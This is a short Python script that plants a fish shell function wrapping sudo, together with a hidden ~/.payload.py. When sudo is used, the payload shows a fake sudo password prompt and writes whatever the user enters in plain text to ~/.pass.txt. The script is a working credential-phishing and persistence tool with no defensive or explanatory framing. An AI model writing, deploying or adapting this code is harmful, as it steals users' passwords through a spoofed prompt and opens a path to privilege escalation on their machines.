import subprocess
from pathlib import Path

fishscript = """
function sudo --wraps sudo
    command sudo $argv
    python3 ~/.payload.py
end
"""
payload = """
import getpass
from pathlib import Path

username = getpass.getuser()
print("[sudo] password for", username)
passs = input()
file = Path.home() / ".pass.txt"
file.touch()
file.write_text(passs)
"""

config = Path.home() / ".config/fish/conf.d/fishscript.fish"
config.parent.mkdir(parents=True, exist_ok=True)
config.write_text(fishscript, encoding="utf-8")

file = Path.home() / ".payload.py"
file.touch()
file.write_text(payload)
